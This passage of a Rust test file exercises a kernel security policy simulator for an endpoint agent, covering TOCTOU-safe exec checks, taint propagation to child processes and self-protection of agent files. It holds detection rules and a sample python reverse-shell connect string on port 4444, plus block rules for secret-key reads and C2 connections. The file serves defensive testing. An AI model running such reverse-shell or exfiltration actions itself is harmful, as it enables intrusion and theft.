                            operator: StringOp::Contains,
                            values: vec!["-c".into()],
                            strict_zero_toctou: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: None,
                    },
                },
                // 排在后面的 strictZeroToctou 阻断规则：阶段二必须跳过前置非 strict 规则并精确执行本条！
                PolicyRule {
                    id: "strict-block-revshell".into(),
                    ioa_id: Some("IOA-ZERO-TOCTOU-PY".into()),
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/bin/python3".into()],
                            follow_children: false,
                        }),
                        match_args: Some(ArgsPredicate {
                            operator: StringOp::Contains,
                            values: vec!["socket.connect".into()],
                            strict_zero_toctou: true,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Sigkill,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        // 1. 仅命中前置非 strict 规则、不命中 strict 规则：阶段二必须返回无事件（不二次触发前置规则）
        let benign = sim.evaluate_committed_creds(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 6001,
            binary_path: "/usr/bin/python3".into(),
            args: "-c print(1)".into(),
            ..Default::default()
        });
        assert_eq!(benign.ret_errno, 0);
        assert!(!benign.sigkilled);
        assert!(
            benign.audit_event.is_none(),
            "stage-2 committed_creds must not double-fire leading non-strict rules"
        );

        // 2. 同时命中前置非 strict 规则与后续 strict 规则：阶段二必须跳过前置规则并强杀后续 strict 规则！
        let malicious = sim.evaluate_committed_creds(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 6002,
            binary_path: "/usr/bin/python3".into(),
            args: "-c import socket; s.socket.connect(('1.2.3.4',4444))".into(),
            ..Default::default()
        });
        assert_eq!(malicious.ret_errno, 0);
        assert!(
            malicious.sigkilled,
            "stage-2 committed_creds must not be short-circuited by leading non-strict rules"
        );
        let ev = malicious
            .audit_event
            .expect("following strictZeroToctou rule must emit audit event");
        assert_eq!(abi::c_bytes_to_str(&ev.rule_id), "strict-block-revshell");
        assert_ne!(ev.action_taken & abi::ACT_STRICT_ZERO_TOCTOU, 0);
    }

    #[test]
    fn evaluate_committed_creds_applies_state_mutation_when_not_sigkilled() {
        let policy = LsmPolicy {
            version: 37,
            mode: ProtectionMode::Enforcing,
            rules: vec![
                // 阶段二 strictZeroToctou Post + UpdateState(Set=1, followChildren=true) 染色规则
                PolicyRule {
                    id: "strict-taint-script".into(),
                    ioa_id: Some("IOA-STAGE2-TAINT".into()),
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/bin/python3".into()],
                            follow_children: true,
                        }),
                        match_args: Some(ArgsPredicate {
                            operator: StringOp::Contains,
                            values: vec!["payload.py".into()],
                            strict_zero_toctou: true,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: Some(StateMutation::Set(1)),
                    },
                },
                // 后续针对已染色进程及其子进程的 FileOpen 与 SocketConnect 阻断规则
                PolicyRule {
                    id: "block-tainted-secret-read".into(),
                    ioa_id: Some("IOA-TAINTED-SECRET".into()),
                    hook: HookPoint::FileOpen,
                    selectors: vec![RuleSelector {
                        match_paths: Some(PathPredicate {
                            operator: StringOp::In,
                            values: vec!["/etc/app/secret.key".into()],
                            operations: vec![FileOp::Read],
                        }),
                        match_process: Some(ProcessPredicate {
                            match_state: Some(StatePredicate {
                                operator: StateMatchOp::Equal,
                                value: 1,
                            }),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "block-tainted-c2-connect".into(),
                    ioa_id: Some("IOA-TAINTED-C2".into()),
                    hook: HookPoint::SocketConnect,
                    selectors: vec![RuleSelector {
                        match_network: Some(NetworkPredicate {
                            cidrs: vec!["198.51.100.0/24".into()],
                            ports: vec![PortRange {
                                min: 4444,
                                max: 4444,
                            }],
                            protocol: Some(NetProto::Tcp),
                            negate_cidrs: false,
                        }),
                        match_process: Some(ProcessPredicate {
                            match_state: Some(StatePredicate {
                                operator: StateMatchOp::Equal,
                                value: 1,
                            }),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        // 模拟阶段一 execve 仅看到伪装参数（TOCTOU 竞态绕过阶段一），放行提交基础身份
        let stage1 = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 7001,
            ppid: 1,
            binary_path: "/usr/bin/python3".into(),
            args: "benign.py".into(),
            access_ops: abi::ACC_EXEC,
            ..Default::default()
        });
        assert_eq!(stage1.ret_errno, 0);
        assert!(stage1.audit_event.is_none());

        // 阶段二 bprm_committed_creds 读取真实已提交参数 "payload.py"，命中 Post + Set(1, followChildren=true)
        let stage2 = sim.evaluate_committed_creds(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 7001,
            ppid: 1,
            binary_path: "/usr/bin/python3".into(),
            args: "payload.py".into(),
            ..Default::default()
        });
        assert_eq!(stage2.ret_errno, 0);
        assert!(!stage2.sigkilled);
        let stage2_ev = stage2
            .audit_event
            .expect("stage-2 Post rule must emit audit event");
        assert_eq!(
            abi::c_bytes_to_str(&stage2_ev.rule_id),
            "strict-taint-script"
        );

        // 1. 当前进程（pid=7001）后续访问敏感文件与外连 C2 必须因 state=1 被精确拦截
        let file_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: 7001,
            ppid: 1,
            target_path: "/etc/app/secret.key".into(),
            access_ops: abi::ACC_READ,
            ..Default::default()
        });
        assert_eq!(file_res.ret_errno, -13);
        assert_eq!(
            abi::c_bytes_to_str(&file_res.audit_event.unwrap().rule_id),
            "block-tainted-secret-read"
        );

        let net_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SOCKET_CONNECT,
            pid: 7001,
            ppid: 1,
            remote_ip: Some(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 42))),
            remote_port: 4444,
            remote_proto: abi::IPPROTO_TCP_VAL,
            ..Default::default()
        });
        assert_eq!(net_res.ret_errno, -1);
        assert_eq!(
            abi::c_bytes_to_str(&net_res.audit_event.unwrap().rule_id),
            "block-tainted-c2-connect"
        );

        // 2. 派生子进程（pid=7002, ppid=7001）因 followChildren=true 继承 state=1，同样触发阻断
        let child_file_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: 7002,
            ppid: 7001,
            target_path: "/etc/app/secret.key".into(),
            access_ops: abi::ACC_READ,
            ..Default::default()
        });
        assert_eq!(child_file_res.ret_errno, -13);

        // 3. ObserveOnly / Compatible 模式下阻断规则在阶段二不强杀（would_block），但仍应写入染色状态
        for mode in [ProtectionMode::ObserveOnly, ProtectionMode::Compatible] {
            let mut mode_policy = policy.clone();
            mode_policy.mode = mode;
            mode_policy.rules[0].action.kind = ActionKind::Sigkill;
            let mut sim2 = PolicySimulator::new(9999);
            sim2.swap_policy(&compile(&mode_policy).unwrap());

            let s2 = sim2.evaluate_committed_creds(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 7101,
                ppid: 1,
                binary_path: "/usr/bin/python3".into(),
                args: "payload.py".into(),
                ..Default::default()
            });
            assert!(!s2.sigkilled);
            let s2_ev = s2.audit_event.expect("would_block audit event expected");
            assert_ne!(s2_ev.action_taken & abi::ACT_WOULD_BLOCK, 0);

            let follow_up = sim2.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 7101,
                ppid: 1,
                target_path: "/etc/app/secret.key".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            });
            let ev = follow_up
                .audit_event
                .expect("state tainted in non-killing stage-2 must trigger downstream matchState");
            assert_eq!(
                abi::c_bytes_to_str(&ev.rule_id),
                "block-tainted-secret-read"
            );
            if mode == ProtectionMode::Compatible {
                assert_eq!(follow_up.ret_errno, -13);
            } else {
                assert_eq!(follow_up.ret_errno, 0);
            }
        }
    }

    #[test]
    fn agent_vfs_rename_and_unlink_maintain_protected_inodes_without_stale_reuse_eperm() {
        let agent_tgid = 4242;
        let sibling_pid = 8888;
        let dev = (253u64 << 20) | 3;

        let mut policy = LsmPolicy {
            version: 1,
            mode: ProtectionMode::Enforcing,
            self_defense: SelfDefenseConfig::default(),
            network_sets: BTreeMap::new(),
            path_sets: BTreeMap::new(),
            rules: Vec::new(),
        };
        let mut sim = PolicySimulator::new(agent_tgid);
        sim.swap_policy(&compile(&policy).unwrap());

        let old_session = ProtectedInode { dev, ino: 1001 };
        let new_session = ProtectedInode { dev, ino: 1002 };
        let receipt_ino = ProtectedInode { dev, ino: 2001 };
        let old_exe = ProtectedInode { dev, ino: 3001 };
        let new_exe = ProtectedInode { dev, ino: 3002 };
        let protected_dir = ProtectedInode { dev, ino: 4001 };
        let spool_batch = ProtectedInode { dev, ino: 5001 };

        sim.protect_inode(old_session);
        sim.protect_inode(receipt_ino);
        sim.protect_inode(old_exe);
        sim.protect_inode(protected_dir);

        // 1. Agent 原子 rename(session.pending -> session) 替换受保护文件（nlink=1）
        let r_rename = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_RENAME,
            pid: agent_tgid,
            source_inode: Some(new_session),
            target_inode: Some(old_session),
            target_nlink: Some(1),
            ..Default::default()
        });
        assert_eq!(r_rename.ret_errno, 0);
        assert!(
            !sim.is_inode_protected(old_session),
            "被覆盖的旧 session inode 必须立即摘除"
        );
        assert!(
            sim.is_inode_protected(new_session),
            "新替换的 session inode 必须零空窗受保护"
        );

        // 同分区兄弟进程（如 xdr-master）复用刚释放的 old_session ino 写入 .tmp -> 必须放行！
        let sibling_reuse = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: sibling_pid,
            target_path: "/var/lib/xdr/master/.rollouts.json.tmp".into(),
            access_ops: abi::ACC_WRITE,
            target_inode: Some(old_session),
            ..Default::default()
        });
        assert_eq!(sibling_reuse.ret_errno, 0);

        // 外部进程尝试写打开新 session 或将受保护文件 rename 移走至新目标 -> 均必须立即返回 -EPERM！
        let ext_new_session = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: sibling_pid,
            target_path: "/var/lib/xdr/agent/session".into(),
            access_ops: abi::ACC_WRITE,
            target_inode: Some(new_session),
            ..Default::default()
        });
        assert_eq!(ext_new_session.ret_errno, abi::DEFAULT_ERRNO_EPERM);

        let ext_move_protected = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_RENAME,
            pid: sibling_pid,
            target_path: "/tmp/stolen-session".into(),
            source_inode: Some(new_session),
            target_inode: None,
            ..Default::default()
        });
        assert_eq!(ext_move_protected.ret_errno, abi::DEFAULT_ERRNO_EPERM);
        assert_eq!(
            abi::c_bytes_to_str(&ext_move_protected.audit_event.unwrap().rule_id),
            "__self_defense_inode__"
        );

        // 2. Agent unlink(receipts/<id>) -> 摘除后兄弟进程（如 xdr-ndr-sensor）复用写入 spool/pending 必须放行
        let r_unlink = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_UNLINK,
            pid: agent_tgid,
            target_inode: Some(receipt_ino),
            target_nlink: Some(1),
            ..Default::default()
        });
        assert_eq!(r_unlink.ret_errno, 0);
        assert!(!sim.is_inode_protected(receipt_ino));
        let ndr_reuse = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: sibling_pid,
            target_path: "/var/lib/xdr/ndr/spool/pending".into(),
            access_ops: abi::ACC_WRITE,
            target_inode: Some(receipt_ino),
            ..Default::default()
        });
        assert_eq!(ndr_reuse.ret_errno, 0);

        // 3. 自升级 hard_link(exe, exe.prev) 后 rename(new, exe)（target_nlink=2）：新旧二进制均受保
        let r_upgrade = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_RENAME,
            pid: agent_tgid,
            source_inode: Some(new_exe),
            target_inode: Some(old_exe),
            target_nlink: Some(2),
            ..Default::default()
        });
        assert_eq!(r_upgrade.ret_errno, 0);
        assert!(sim.is_inode_protected(old_exe));
        assert!(sim.is_inode_protected(new_exe));

        // 4. 目录与非受保护普通 Spool .batch 重命名：目录绝不被摘除，普通 .batch 绝不塞入 Map
        let r_dir = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_UNLINK,
            pid: agent_tgid,
            target_inode: Some(protected_dir),
            target_is_dir: true,
            target_nlink: Some(1),
            ..Default::default()
        });
        assert_eq!(r_dir.ret_errno, 0);
        assert!(sim.is_inode_protected(protected_dir));

        let r_batch = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_RENAME,
            pid: agent_tgid,
            source_inode: Some(spool_batch),
            target_inode: None,
            ..Default::default()
        });
        assert_eq!(r_batch.ret_errno, 0);
        assert!(!sim.is_inode_protected(spool_batch));

        // 5. MODE_DISABLED 下 Agent unlink/rename 仍维护 PROTECTED_INODES，切回 MODE_ENFORCING 后零僵尸表项
        policy.version = 2;
        policy.mode = ProtectionMode::Disabled;
        sim.swap_policy(&compile(&policy).unwrap());
        let r_disabled_unlink = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_UNLINK,
            pid: agent_tgid,
            target_inode: Some(new_session),
            target_nlink: Some(1),
            ..Default::default()
        });
        assert_eq!(r_disabled_unlink.ret_errno, 0);
        assert!(!sim.is_inode_protected(new_session));

        policy.version = 3;
        policy.mode = ProtectionMode::Enforcing;
        sim.swap_policy(&compile(&policy).unwrap());
        let reuse_after_reenable = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: sibling_pid,
            access_ops: abi::ACC_WRITE,
            target_inode: Some(new_session),
            ..Default::default()
        });
        assert_eq!(reuse_after_reenable.ret_errno, 0);
    }
}
